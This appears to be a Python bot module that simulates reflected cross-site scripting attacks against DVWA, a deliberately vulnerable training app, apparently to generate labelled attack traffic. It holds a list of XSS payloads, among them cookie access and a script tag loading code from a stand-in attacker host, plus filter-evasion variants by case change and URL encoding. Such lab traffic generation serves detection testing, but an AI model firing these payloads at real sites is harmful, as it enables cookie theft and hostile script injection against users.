"""Reflected XSS against DVWA: one GET with a script test string in the `name` parameter per step."""
from bots.common import http

ATTACK_TYPE = "xss"
DEFAULT_RATE = 1.0
TARGET_KEYS = ("dvwa",)
EVENTS_PER_ACTION = 1.0

PAYLOADS = ["<script>alert({n})</script>", "<script>alert('xss')</script>", "<script>document.cookie</script>",
            "\"><script>alert(document.domain)</script>", "<script src=http://attacker.example/x.js></script>",
            "<img src=x onerror=alert({n})>", "<svg/onload=alert({n})>", "<body onload=alert({n})>",
            "' onmouseover='alert({n})", "javascript:alert({n})", "<iframe src=\"javascript:alert({n})\">"]


def step(ctx):
    rng = ctx.rng
    payload = rng.choice(PAYLOADS).format(n=rng.randint(1, 999))
    if rng.random() < 0.3:
        payload = payload.replace("script", rng.choice(["ScRiPt", "SCRIPT"])).replace("alert", "confirm")
    if rng.random() < 0.15:
        payload = payload.replace("<", "%3C").replace(">", "%3E")  # double-encoded on the wire
    if rng.random() < 0.2:
        payload = rng.choice(["Maria", "John", "test"]) + payload
    http(ctx, "GET", f"{ctx.targets['dvwa']}/vulnerabilities/xss_r/",
         params={"name": payload}, cookies={"security": "low"})
